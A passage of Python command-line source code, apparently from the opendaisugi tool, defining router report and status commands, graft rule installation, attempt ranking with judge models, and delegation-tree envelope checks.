    Reads the router turn journal, clusters repeated asks by embedding similarity
    (paraphrases included), and prints the clusters ranked by the frontier tokens
    they've collectively cost — the biggest, most-repeated asks are exactly the
    ones worth turning into a reusable pathway first. Tokens first, dollars
    alongside. LLM-free: this only aggregates journal numbers and, per cluster,
    does one read-only pathway-store lookup to flag a repeat that's already
    reusable. It never mints a pathway.
    """
    from opendaisugi.pathway_store import PathwayStore
    from opendaisugi.router_distill import rank_reuse_candidates
    from opendaisugi.router_journal import RouterJournal

    journal_path = data_dir / "router" / "turns.jsonl"
    records = RouterJournal(path=journal_path).load()
    if not records:
        typer.echo("no turns recorded yet — run `daisugi router serve` to start journaling.")
        return

    db = data_dir / "pathways.db"
    pathway_store = PathwayStore(db) if db.exists() else None

    try:
        candidates = rank_reuse_candidates(records, pathway_store=pathway_store)
    except ImportError as e:
        typer.echo(str(e), err=True)
        raise typer.Exit(code=2)

    if not candidates:
        typer.echo("no repeated asks found yet.")
        return

    typer.echo(f"{'rank':>4}  {'occ':>4}  {'tokens':>10}  {'dollars':>9}  reusable?  task")
    for i, c in enumerate(candidates[:top], start=1):
        task_display = " ".join(c.cluster.representative_task.split())
        if len(task_display) > 70:
            task_display = task_display[:67] + "..."
        reusable = "yes" if c.already_reusable else "no"
        typer.echo(
            f"{i:>4}  {c.cluster.count:>4}  {c.total_tokens:>10,}  "
            f"${c.total_dollars:>8.2f}  {reusable:>9}  {task_display}"
        )


@router_app.command("report")
def router_report_cmd(
    data_dir: Path = typer.Option(
        DEFAULT_DATA_DIR,
        "--data-dir",
        help="Daisugi data directory (reads <data-dir>/router/turns.jsonl).",
    ),
) -> None:
    """Calibrate the router on a real recorded day: realized routing + potential reuse.

    Reads the router turn journal and prints three clearly-separated sections: what
    routing has ALREADY saved (measured, straight off the journal), what repeat-driven
    reuse COULD additionally save (a ceiling — every repeat-after-the-first served from a
    perfect, fresh cache, which nothing here does yet), and the two combined. Tokens
    first, dollars alongside. LLM-free except for the same one embed call
    `distill-repeats` uses to cluster repeats (requires the [search] extra).
    """
    from opendaisugi.router_journal import RouterJournal
    from opendaisugi.router_report import (
        build_report,
        build_target_share_table,
        format_target_share_table,
    )

    journal_path = data_dir / "router" / "turns.jsonl"
    records = RouterJournal(path=journal_path).load()
    if not records:
        typer.echo("no turns recorded yet — run `daisugi router serve` to start journaling.")
        return

    # The share table needs no embedder, so it prints before the reuse
    # sections that do.
    share = build_target_share_table(records)
    if share:
        typer.echo("Switchyard targets, measured. Each turn is booked by the target it names:")
        for line in format_target_share_table(share):
            typer.echo(line)
        typer.echo("")

    try:
        report = build_report(records)
    except ImportError as e:
        typer.echo(str(e), err=True)
        raise typer.Exit(code=2) from e

    typer.echo("Routing (realized) — measured from turns already run:")
    typer.echo(f"  turns:                 {report.turns}")
    typer.echo(f"  downgraded turns:      {report.downgraded_turns}")
    typer.echo(f"  frontier tokens saved: {report.routing_frontier_tokens_saved:,}")
    typer.echo(f"  dollars saved:         ${report.routing_dollars_saved:.2f}")
    typer.echo(f"  blended multiplier:    {report.routing_multiplier:.2f}x")
    typer.echo(f"  local-rung turns:      {report.local_turns}")
    typer.echo("")
    typer.echo("Prompt cache (measured) — the provider's own usage split:")
    typer.echo(f"  cache read tokens:     {report.cache_read_tokens:,}")
    typer.echo(f"  cache write tokens:    {report.cache_creation_tokens:,}")
    typer.echo(f"  cache hit rate:        {report.cache_hit_rate:.1%} of all input")
    typer.echo("")
    typer.echo("Reuse opportunity (ceiling) — NOT measured, assumes perfect fresh reuse:")
    typer.echo(f"  repeat clusters:       {report.repeat_clusters}")
    typer.echo(f"  recoverable tokens:    {report.reuse_recoverable_tokens:,}")
    typer.echo(f"  recoverable dollars:   ${report.reuse_recoverable_dollars:.2f}")
    typer.echo("")
    typer.echo("Combined (ceiling) — realized routing plus the reuse ceiling above:")
    typer.echo(f"  frontier tokens saved: {report.combined_frontier_tokens_saved:,}")
    typer.echo(f"  blended multiplier:    {report.combined_multiplier:.2f}x")
    typer.echo("")
    typer.echo(
        "note: the Reuse and Combined figures are a CEILING, assuming every repeat-after-"
        "the-first is served from a perfect, fresh cache — only Routing above is measured."
    )


@router_app.command("status")
def router_status_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show the routing mode, the Switchyard binary, each running child, and recent turns.

    Each child is read from its own state file, <data-dir>/router/switchyard-PORT.json.
    A child whose pid is gone, or is no longer switchyard-server, is shown
    as a stale state file. Health is probed on the host and port each running
    child uses. Who pays is the record the router wrote at start, from the
    per-port config copy that child loaded. Recent turns
    and target shares come from the router's own turn journal.
    """
    from opendaisugi import router_status
    from opendaisugi import routing_switchyard as sy
    from opendaisugi.config import load_config
    from opendaisugi.router_journal import RouterJournal
    from opendaisugi.router_report import build_target_share_table, format_target_share_table

    cfg = load_config(data_dir / "config.yaml")
    binary = sy.locate_binary()
    version = sy.binary_version() if binary else None
    children = []
    unreadable = []
    for path, state in sy.list_states(data_dir):
        if state is None:
            unreadable.append(str(path))
            continue
        auth = state.get("auth")
        running = sy.child_is_running(state["pid"])
        children.append(
            {
                "pid": state["pid"],
                "host": state["host"],
                "port": state["port"],
                "running": running,
                "healthy": running and sy.probe_health(state["host"], state["port"]),
                "config_path": state.get("config_path"),
                "route_id": state.get("route_id") or cfg.switchyard_route_id,
                "auth": auth if isinstance(auth, dict) else None,
                "state_file": str(path),
            }
        )
    targets = sy.targets_from_config(cfg)
    next_auth = sy.client_auth_modes(targets) if targets else None
    records = RouterJournal(path=data_dir / "router" / "turns.jsonl").load()
    recent = [r for r in records if r.tier == "tier-switchyard"][-10:]
    share = build_target_share_table(records)
    weeks = router_status.weekly(data_dir)
    spawn_state = router_status.spawn_state(data_dir)
    trial = router_status.trial_state(data_dir)
    knn_state = None
    if cfg.routing_mode in ("knn", "model"):
        from opendaisugi.route_knn import OutcomeStore, outcome_summary

        knn_state = outcome_summary(OutcomeStore(data_dir / "router" / "routing.db"))

    if json_output:
        typer.echo(
            json.dumps(
                {
                    **({"knn": knn_state} if knn_state is not None else {}),
                    "routing_mode": cfg.routing_mode,
                    "binary": binary,
                    "version": version,
                    "children": children,
                    "unreadable_state_files": unreadable,
                    "next_start_auth": next_auth,
                    "targets": [asdict(row) for row in share],
                    "recent_turns": [
                        {"task": r.task, "model": r.model, "downgraded": r.downgraded}
                        for r in recent
                    ],
                    "weeks": weeks,
                    "escalation_built": False,
                    "spawn": spawn_state,
                    "trial": trial,
                }
            )
        )
        return

    typer.echo(f"configured routing mode: {cfg.routing_mode}")
    typer.echo(f"  binary:  {binary or 'not found. Install it with: ' + sy.INSTALL_CMD}")
    if version:
        typer.echo(f"  version: {version}")
    live = [c for c in children if c["running"]]
    if live:
        typer.echo("running routing mode: switchyard")
    for child in children:
        if not child["running"]:
            typer.echo(
                f"  stale state file: {child['state_file']}. Pid {child['pid']} is not a running "
                "switchyard-server. Clear it with: daisugi router stop"
            )
    for child in live:
        status = "healthy" if child["healthy"] else "not answering"
        typer.echo(
            f"  child:   pid {child['pid']} on {child['host']}:{child['port']}, {status}, "
            f"route {child['route_id']}"
        )
        typer.echo(f"    config: {child['config_path']}")
        if child["auth"]:
            typer.echo(f"    capable auth:   {child['auth']['capable']}")
            typer.echo(f"    efficient auth: {child['auth']['efficient']}")
        else:
            typer.echo("    auth: not recorded at start")
    if not live:
        typer.echo(
            "  child:   not running. Start it with: daisugi router serve --routing-mode switchyard"
        )
        if next_auth:
            typer.echo(f"  capable auth at next start:   {next_auth['capable']}")
            typer.echo(f"  efficient auth at next start: {next_auth['efficient']}")
    for path in unreadable:
        typer.echo(
            f"  unreadable state file: {path}. Remove it by hand, or run daisugi router stop."
        )
    if share:
        typer.echo("  targets:")
        for line in format_target_share_table(share):
            typer.echo(f"  {line}")
    typer.echo(f"  recent turns, last {len(recent)}:")
    for r in recent:
        label = " ".join(r.task.split())[:60]
        saved = "saving" if r.downgraded else "no saving"
        typer.echo(f"    {label!r:62}  {r.model}  {saved}")
    if knn_state is not None:
        typer.echo(
            f"knn outcomes: {knn_state['booked']} booked (good {knn_state['good']}, "
            f"bad {knn_state['bad']}, unknown {knn_state['unknown']}) in {knn_state['path']}"
        )
        typer.echo(f"  recent knn turns, last {len(knn_state['recent'])}:")
        for t in knn_state["recent"]:
            typer.echo(f"    {t['turn_id']}  {t['model']}  {t['outcome']}")
        typer.echo("  set an outcome by hand with: daisugi route feedback <turn-id> good|bad")
    typer.echo("by week (UTC), newest first; escalation is not built yet:")
    if not weeks:
        typer.echo("  no turns and no delegations recorded")
    for w in weeks:
        typer.echo(f"  {router_status.week_line(w)}")
    for line in router_status.spawn_lines(spawn_state):
        typer.echo(line)
    if trial is not None:
        for line in router_status.trial_lines(trial):
            typer.echo(line)


@router_app.command("label")
def router_label_cmd(
    session: str = typer.Argument(..., help="The warden's session id."),
    outcome: str = typer.Argument(..., help="pass or fail."),
    note: str | None = typer.Option(None, "--note", help="Why, in a few words."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Print the row as JSON."),
) -> None:
    """Record whether a session's task succeeded: the outcome a graft trial
    counts. The last label of a session wins. The operator's command: the
    warden denies an agent that runs it.
    """
    from opendaisugi import router_status

    if outcome not in router_status.OUTCOMES:
        typer.echo("Error: OUTCOME must be pass or fail.", err=True)
        raise typer.Exit(code=2)
    if not router_status.session_ok(session):
        typer.echo(
            "Error: SESSION must be a session id as the warden names it: 1 to 128 of "
            "A-Z a-z 0-9 . _ -, with no dot at either end.",
            err=True,
        )
        raise typer.Exit(code=2)
    if note is not None and len(note) > router_status.MAX_NOTE_CHARS:
        typer.echo(
            f"Error: --note must be at most {router_status.MAX_NOTE_CHARS} characters.", err=True
        )
        raise typer.Exit(code=2)
    try:
        row = router_status.write_label(data_dir, session, outcome, note)
    except OSError:
        typer.echo(
            f"Error: the label could not be written to {router_status.labels_path(data_dir)}.",
            err=True,
        )
        raise typer.Exit(code=1) from None
    if json_output:
        typer.echo(json.dumps(row))
        return
    typer.echo(f"labeled {session}: {outcome}")


@router_app.command("stop")
def router_stop_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
) -> None:
    """Stop every switchyard-server that a router started and left running.

    A router stops its own child when it exits, and on Linux the kernel stops
    the child when its router is killed. Use this for what is left. A pid
    gets a signal only when its command line still names switchyard-server.
    """
    from opendaisugi.routing_switchyard import list_states, stop_switchyard

    states = list_states(data_dir)
    if not states:
        typer.echo("no switchyard-server state file; nothing to stop")
        return
    for path, _state in states:
        typer.echo(stop_switchyard(path, wait_s=5.0))


def _graft_id_ok(rule_id: str) -> None:
    from opendaisugi.graft_install import valid_id

    if not valid_id(rule_id):
        typer.echo("Error: --id must be 1 to 64 of A-Z a-z 0-9 . _ -", err=True)
        raise typer.Exit(code=2)


@graft_app.command("install")
def graft_install_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    rule_id: str = typer.Option("big-read", "--id", help="The rule's id and file name."),
    state: str = typer.Option(
        "audit",
        "--state",
        help="audit (only records), trial (acts in the seeded graft arm of sessions) or active.",
    ),
    lines: int = typer.Option(350, "--file-lines-over", help="Redirect reads of more lines."),
    allow_remote: bool = typer.Option(
        False, "--allow-remote", help="Let the router pick a remote worker the envelope grants."
    ),
    seed: int | None = typer.Option(
        None, "--seed", help="With --state trial: the seed that splits sessions (default 0)."
    ),
) -> None:
    """Write the large-read graft rule into <data-dir>/warden/grafts.

    Refuses, and writes nothing, when a harness settings file holds a
    PreToolUse hook that is not the warden or the capture hook: such a hook may
    rewrite a tool's input after the warden saw it. The warden is not changed.
    """
    from opendaisugi import graft_install
    from opendaisugi._state_files import StateWriteRefused
    from opendaisugi.spawn import MAX_SEED

    _graft_id_ok(rule_id)
    if state not in graft_install.STATES:
        typer.echo("Error: --state must be audit, trial or active.", err=True)
        raise typer.Exit(code=2)
    if seed is not None and state != "trial":
        typer.echo("Error: --seed needs --state trial.", err=True)
        raise typer.Exit(code=2)
    if seed is not None and not 0 <= seed <= MAX_SEED:
        typer.echo("Error: --seed must be from 0 to 2**53.", err=True)
        raise typer.Exit(code=2)
    if lines < 1:
        typer.echo("Error: --file-lines-over must be 1 or more.", err=True)
        raise typer.Exit(code=2)
    try:
        got = graft_install.install(
            data_dir / "warden",
            home=Path.home(),
            cwd=Path.cwd(),
            rule_id=rule_id,
            state=state,
            lines=lines,
            allow_remote=allow_remote,
            seed=seed,
        )
    except StateWriteRefused as exc:
        typer.echo(f"not installed: {exc}", err=True)
        raise typer.Exit(code=1) from exc
    if isinstance(got, graft_install.Refused):
        typer.echo(got.line, err=True)
        raise typer.Exit(code=1)
    shown = got.state if got.seed is None else f"{got.state}, seed {got.seed}"
    typer.echo(
        f"Installed graft rule {got.rule_id} (version {got.version}, state {shown}, "
        f"reads over {got.lines} lines): {got.path}"
    )


@graft_app.command("status")
def graft_status_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show the graft rule files, the one in force, and any rival PreToolUse hook."""
    from opendaisugi import graft_install

    doc = graft_install.status(data_dir / "warden", home=Path.home(), cwd=Path.cwd())
    if json_output:
        typer.echo(json.dumps(doc, indent=2))
        return
    typer.echo(graft_install.status_text(doc), nl=False)


@graft_app.command("remove")
def graft_remove_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    rule_id: str = typer.Option("big-read", "--id", help="The rule's id and file name."),
) -> None:
    """Remove a graft rule file. The warden is not changed."""
    from opendaisugi import graft_install
    from opendaisugi._state_files import StateWriteRefused

    _graft_id_ok(rule_id)
    try:
        removed, path = graft_install.remove(data_dir / "warden", rule_id)
    except StateWriteRefused as exc:
        typer.echo(f"not removed: {exc}", err=True)
        raise typer.Exit(code=1) from exc
    if removed:
        typer.echo(f"Removed graft rule {rule_id}: {path}")
    else:
        typer.echo(f"No graft rule {rule_id} at {path}.")


def _rank_read(path: Path) -> Any:
    from opendaisugi import rank

    try:
        doc = json.loads(path.read_bytes().decode("utf-8"))
    except (ValueError, RecursionError) as e:
        _fail(
            f"Tried to read the attempts in {path}.",
            f"It did not parse: {str(e).splitlines()[0]}",
            "Fix the file and run again.",
            code=2,
        )
    try:
        return rank.parse(doc)
    except rank.RankError as e:
        _fail(
            f"Tried to rank the attempts in {path}.", str(e), "Fix the file and run again.", code=2
        )


def _rank_fit(r: Any, data_dir: Path) -> dict[str, Any]:
    """The fit, with the journal's comparisons and owner answers standing in
    for any the file does not carry. Reads only."""
    from opendaisugi import rank

    warnings: list[str] = []
    comps = None
    if not r.comparisons:  # none, or an empty list: the journal supplies the votes
        comps, bad = rank.journal_comparisons(data_dir, r.ranking_id)
        if bad:
            warnings.append(f"{bad} rows of the comparison journal did not read; skipped")
    owner = None
    if r.owner is None:
        owner = rank.owner_answers(data_dir, r.ranking_id, {a.id: a for a in r.attempts}, warnings)
    weights = None
    if comps is not None:
        # The journal supplies the votes: each judge weighs by its record (W3K-2).
        judges = sorted({*r.policy.judges, *(c.judge for c in comps)})
        if judges:
            seed = rank.seed_of(r, comps, owner if owner is not None else r.owner or [])
            weights, _ = rank.weights_for(data_dir, judges, seed)
    return rank.fit(r, comparisons=comps, owner=owner, warnings=warnings, weights=weights)


@rank_app.command("fit")
def rank_fit_cmd(
    attempts_path: Path = typer.Argument(
        ..., exists=True, readable=True, help="Path to the attempts JSON."
    ),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Rank the attempts: eliminate, then quality, then the judges' votes, then cost.

    Calls no model and writes nothing. Exit codes: 0 ranked or single, 3
    provisional, 1 none survived, 2 bad input.
    """
    from opendaisugi import rank

    r = _rank_read(attempts_path)
    res = _rank_fit(r, data_dir)
    if json_output:
        typer.echo(json.dumps(res, indent=2))
    else:
        typer.echo(rank.fit_text(res), nl=False)
    raise typer.Exit(code=rank.EXIT[res["status"]])


@rank_app.command("choose")
def rank_choose_cmd(
    attempts_path: Path = typer.Argument(
        ..., exists=True, readable=True, help="Path to the attempts JSON."
    ),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Rank the attempts, take the leader, and open a card when there was a choice.

    The runner goes on with the leader; the owner answers the card later.
    Exit codes as for fit.
    """
    from opendaisugi import rank

    r = _rank_read(attempts_path)
    res = _rank_fit(r, data_dir)
    t = rank.now()
    rows = rank.sweep(data_dir, t)
    cid = None
    recorded = False
    if len(res["order"]) > 1:
        row = rank.opened_row(r, res, now=t)
        cid = row["choice_id"]
        if all(c.id != cid for c in rank.read_cards(data_dir)):
            rows.append(row)
            recorded = True
    rank.append_rows(data_dir, rows)
    if json_output:
        typer.echo(json.dumps({"ranking": res, "choice_id": cid, "recorded": recorded}, indent=2))
    else:
        typer.echo(rank.fit_text(res), nl=False)
        if cid is None:
            typer.echo("No choice to record: fewer than two attempts survived.")
        elif recorded:
            typer.echo(f"Chose {res['leader']}; card {cid} is open.")
        else:
            typer.echo(f"Choice {cid} is already recorded.")
    raise typer.Exit(code=rank.EXIT[res["status"]])


@rank_app.command("show")
def rank_show_cmd(
    ranking: str | None = typer.Option(None, "--ranking", help="A ranking id."),
    choice: str | None = typer.Option(None, "--choice", help="A choice id."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show a ranking as the journal holds it: votes, choices, card, owner answers.

    Reads only. Exit codes: 0 shown, 1 not found, 2 bad selectors.
    """
    from opendaisugi import rank

    if (ranking is None) == (choice is None):
        typer.echo("Error: Give --ranking or --choice, not both.", err=True)
        raise typer.Exit(code=2)
    try:
        doc = rank.show_doc(data_dir, ranking_id=ranking, choice_id=choice, now=rank.now())
    except rank.RankError as e:
        typer.echo(str(e))
        raise typer.Exit(code=1) from e
    if json_output:
        typer.echo(json.dumps(doc, indent=2))
    else:
        typer.echo(rank.show_text(doc), nl=False)


@rank_app.command("judge")
def rank_judge_cmd(
    attempts_path: Path = typer.Argument(
        ..., exists=True, readable=True, help="Path to the attempts JSON."
    ),
    judge: str | None = typer.Option(None, "--judge", help="PROFILE/MODEL to ask."),
    loop: bool = typer.Option(False, "--loop", help="Repeat until the judges are exhausted."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Ask a judge model to compare the next pair, in both orders, and record the vote.

    A reply that is not A, B or tie, and any call error, records no vote.
    Exit codes: 0 a comparison was recorded, 1 a call failed, 2 bad input,
    3 nothing to judge.
    """
    from opendaisugi import rank, rank_judge

    r = _rank_read(attempts_path)  # checks the file first; exit 2 on bad input
    doc = json.loads(attempts_path.read_bytes().decode("utf-8"))
    if judge is None and not r.policy.judges:
        typer.echo("policy.judges names no judge.", err=True)
        raise typer.Exit(code=3)
    profiles = rank_judge.load_profiles()
    recorded = 0
    last: dict[str, Any] = {}
    while True:
        last = rank_judge.judge_once(
            doc, data_dir, profiles=profiles, env=dict(os.environ), judge=judge, now=rank.now()
        )
        if not last["recorded"]:
            break
        recorded += 1
        if not loop or last["fit"]["next"] is None:
            break
    fit = last["fit"]
    stop = last["reason"] if not last["recorded"] else (fit or {}).get("stop")
    out = {
        "recorded": recorded,
        "stop": stop,
        "why": last["why"],
        "last": {k: last[k] for k in ("pair", "judge", "outcomes")},
        "fit": fit,
    }
    if json_output:
        typer.echo(json.dumps(out, indent=2))
    else:
        typer.echo(f"Recorded {recorded} comparison(s). {last['why']}")
    if recorded:
        raise typer.Exit(code=0)
    raise typer.Exit(code=1 if last.get("reason") == "failed" else 3)


@rank_app.command("judges")
def rank_judges_cmd(
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show how far each judge agrees with the owner, and its current weight.

    Reads only. A judge under 0.5 agreement over 5 answered cards is dropped.
    """
    from opendaisugi import rank

    trust = rank.judge_trust(data_dir)
    doc = {"judges": trust, "weights": rank.judge_weights(trust, "")}
    if json_output:
        typer.echo(json.dumps(doc, indent=2))
    else:
        typer.echo(rank.judges_text(doc), nl=False)


@rank_app.command("pivot")
def rank_pivot_cmd(
    choice: str = typer.Option(..., "--choice", help="The card's choice id."),
    to: str = typer.Option(..., "--to", help="The attempt to switch to."),
    apply: bool = typer.Option(False, "--apply", help="Change the work. Only the owner."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Show what switching a card to another attempt would do; with --apply, do it.

    Undoes only steps the ledger marks reversible, then applies the
    alternative's patch inside the chosen worktree. When the undo would be
    dishonest it prints a follow-up task and changes nothing. Exit codes: 0
    shown or applied, 1 no such choice or not applied, 2 bad attempt.
    """
    from opendaisugi import rank, rank_pivot

    card = next((c for c in rank.read_cards(data_dir) if c.id == choice), None)
    if card is None:
        typer.echo(f"There is no choice {choice}.")
        raise typer.Exit(code=1)
    try:
        p = rank_pivot.plan(card, data_dir, to)
    except rank.RankError as e:
        typer.echo(f"Error: {e}", err=True)
        raise typer.Exit(code=2) from e
    result = rank_pivot.apply(p, data_dir) if apply else None
    if json_output:
        typer.echo(json.dumps({"plan": p, "result": result}, indent=2))
    else:
        typer.echo(rank_pivot.plan_text(p), nl=False)
        if result is not None:
            typer.echo("Applied." if result["applied"] else f"Not applied: {result['why']}")
    if result is not None and not result["applied"]:
        raise typer.Exit(code=1)


@rank_app.command("queue")
def rank_queue_cmd(
    sort: str = typer.Option(
        "reversibility", "--sort", help="reversibility, impact, date or project."
    ),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """List the open cards: what was chosen, why, and what switching would do.

    Reads only: a card whose decay is due is left out and counted.
    """
    from opendaisugi import rank

    if sort not in rank.SORTS:
        typer.echo("Error: --sort must be reversibility, impact, date or project.", err=True)
        raise typer.Exit(code=2)
    doc = rank.queue(data_dir, rank.now(), sort)
    if json_output:
        typer.echo(json.dumps(doc, indent=2))
    else:
        typer.echo(rank.queue_text(doc), nl=False)


def _rank_answer(
    data_dir: Path, cid: str, pick: str | None, json_output: bool, apply: bool = False
) -> None:
    from opendaisugi import rank, rank_pivot

    t = rank.now()
    rows = rank.sweep(data_dir, t)
    rank.append_rows(data_dir, rows)
    card = next((c for c in rank.read_cards(data_dir) if c.id == cid), None)
    what = f"Tried to record an answer on choice {cid}."
    if card is None:
        _fail(what, f"There is no choice {cid}.", "Run daisugi rank queue to see the open cards.")
    if card.answer is not None:
        a = card.answer
        _fail(
            what,
            f"It is answered already: {a['event']} ({a['how']}).",
            "An answer stands; record a new choice to change the work.",
        )
    chosen = card.opened["chosen"]
    surv = [s["id"] for s in card.opened["options"]["survivors"]]
    if pick is not None and pick not in surv:
        _fail(
            what,
            f"{pick} is not an attempt that survived; the survivors are {rank._join(surv)}.",
            "Pick one of them and run again.",
            code=2,
        )
    if pick is None or pick == chosen:
        row = {
            "choice_id": cid,
            "ranking_id": card.opened["ranking_id"],
            "event": "confirmed",
            "how": "drop" if pick is None else "answer",
            "ts": t,
        }
        rank.append_rows(data_dir, [row])
        if json_output:
            typer.echo(
                json.dumps({"choice_id": cid, "event": "confirmed", "chosen": chosen}, indent=2)
            )
        else:
            typer.echo(f"Kept {chosen} on {cid}; recorded as confirmed.")
        return
    sc = rank.switch_cost(card, data_dir, to=pick)
    row = {
        "choice_id": cid,
        "ranking_id": card.opened["ranking_id"],
        "event": "overridden",
        "pick": pick,
        "how": "answer",
        "ts": t,
    }
    rank.append_rows(data_dir, [row])
    pivot = None
    if apply:
        pivot = rank_pivot.apply(rank_pivot.plan(card, data_dir, pick), data_dir)
    if json_output:
        doc = {
            "choice_id": cid,
            "event": "overridden",
            "chosen": chosen,
            "pick": pick,
            "switch": {k: sc[k] for k in ("cost", "undo_steps", "text")},
        }
        if pivot is not None:
            doc["pivot"] = pivot
        typer.echo(json.dumps(doc, indent=2))
    else:
        typer.echo(f"Recorded on {cid}: switch from {chosen} to {pick}.")
        typer.echo(f"What switching will do ({sc['cost']}): {sc['text']}")
        if pivot is None:
            typer.echo("The pick is recorded; the work is not changed yet.")
        elif pivot["applied"]:
            typer.echo(f"The pick is recorded and applied: undid {len(pivot['undone'])} steps.")
        else:
            typer.echo(
                "The pick is recorded; the work is not changed: "
                + (pivot.get("follow_up") or pivot.get("why", ""))
            )
    if pivot is not None and not pivot["applied"]:
        raise typer.Exit(code=1)


@rank_record_app.command("pick")
def rank_pick_cmd(
    choice: str = typer.Argument(..., help="The card's choice id."),
    attempt: str = typer.Argument(..., help="The attempt the owner picks."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
    apply: bool = typer.Option(False, "--apply", help="Then pivot: change the work to the pick."),
) -> None:
    """Pick an attempt on a card: the chosen one confirms it, another overrides it."""
    _rank_answer(data_dir, choice, attempt, json_output, apply)


@rank_record_app.command("drop")
def rank_drop_cmd(
    choice: str = typer.Argument(..., help="The card's choice id."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Drop a card: the chosen attempt is kept, recorded as confirmed."""
    _rank_answer(data_dir, choice, None, json_output)


# ---------------------------------------------------------------------------
# daisugi tree: the delegation tree
# ---------------------------------------------------------------------------


def _envelope_why(exc: Any) -> str:
    """A pydantic ValidationError as one line: each error's place and message."""
    return "; ".join(
        ".".join(str(p) for p in e["loc"]) + ": " + e["msg"] if e["loc"] else e["msg"]
        for e in exc.errors()
    )


def _tree_envelope(path: Path) -> Any:
    """An envelope file (JSON) for the tree commands; a bad one exits 2."""
    from pydantic import ValidationError

    from opendaisugi.models import Envelope

    what = f"Tried to read the envelope in {path}."
    fix = "Fix the file and run again."
    if not path.is_file():
        _fail(what, "There is no such file.", "Fix the path and run again.", code=2)
    try:
        text = path.read_bytes().decode("utf-8")
    except (OSError, UnicodeDecodeError):
        _fail(what, "It could not be read as UTF-8 text.", fix, code=2)
    try:
        doc = json.loads(text)
    except (ValueError, RecursionError) as e:
        _fail(what, f"It did not parse: {str(e).splitlines()[0]}", fix, code=2)
    if not isinstance(doc, dict):
        _fail(what, "It is not a JSON object.", fix, code=2)
    try:
        return Envelope.model_validate(doc)
    except ValidationError as exc:
        _fail(what, f"It is not a valid envelope: {_envelope_why(exc)}", fix, code=2)


def _tree_run(fn: Any) -> Any:
    from opendaisugi.tree import TreeError

    try:
        return fn()
    except TreeError as e:
        _fail(e.what, e.why, e.fix, code=e.code)


_TREE_ROOT_OPT = typer.Option(
    None, "--root", help="Warden state directory (default: the data directory's warden)."
)
_Z3_EDGE_OPT = typer.Option(2000, "--z3-timeout-ms", help="Z3 budget for each proof, in ms.")


def _warden_root_of(root: Path | None, data_dir: Path) -> Path:
    return root if root is not None else data_dir / "warden"


@tree_app.command("check")
def tree_check_cmd(
    parent: Path = typer.Argument(..., help="The parent's envelope (JSON)."),
    child: Path = typer.Argument(..., help="The child's envelope (JSON)."),
    timeout_ms: int = _Z3_EDGE_OPT,
    json_output: bool = typer.Option(False, "--json", help="Machine-readable JSON output."),
) -> None:
    """Prove that the child's envelope fits inside the parent's.

    Writes nothing. Exit codes: 0 the edge holds, 1 refused, 2 bad input.
    """
    from opendaisugi import tree

    res = tree.edge_ok(_tree_envelope(parent), _tree_envelope(child), timeout_ms=timeout_ms)
    if json_output:
        typer.echo(json.dumps(res.doc(), indent=2))
    else:
        typer.echo(tree.edge_text(res), nl=False)
    raise typer.Exit(code=0 if res.holds else 1)


@tree_app.command("root")
def tree_root_cmd(
    envelope: Path = typer.Argument(..., help="The root's envelope (JSON)."),
    session: str = typer.Option(..., "--session", help="The root's session id."),
    tokens: int | None = typer.Option(None, "--tokens", help="The root's token budget."),
    turns: int | None = typer.Option(None, "--turns", help="The root's turn budget."),
    data_dir: Path = typer.Option(DEFAULT_DATA_DIR, "--data-dir", help="Daisugi data directory."),
    root: Path | None = _TREE_ROOT_OPT,
) -> None:
    """Make a root of the tree: the operator's envelope and budget. Only the operator runs this."""
    from opendaisugi import tree

    env = _tree_envelope(envelope)
    path = _tree_run(
        lambda: tree.make_root(
            data_dir, _warden_root_of(root, data_dir), env, session, tokens=tokens, turns=turns
        )
    )
    typer.echo(f"root {session} registered → {path}")


@tree_app.command("spawn")
def tree_spawn_cmd(
    envelope: Path = typer.Argument(..., help="The child's proposed envelope (JSON)."),
    parent: str = typer.Option(..., "--parent", help="The parent's session id."),
    session: str = typer.Option(..., "--session", help="The child's session id."),
    tokens: int | None = typer.Option(None, "--tokens", help="Tokens to reserve for the child."),
    turns: int | None = typer.Option(None, "--turns", help="Turns to reserve for the child."),
    timeout_ms: int = _Z3_EDGE_OPT,
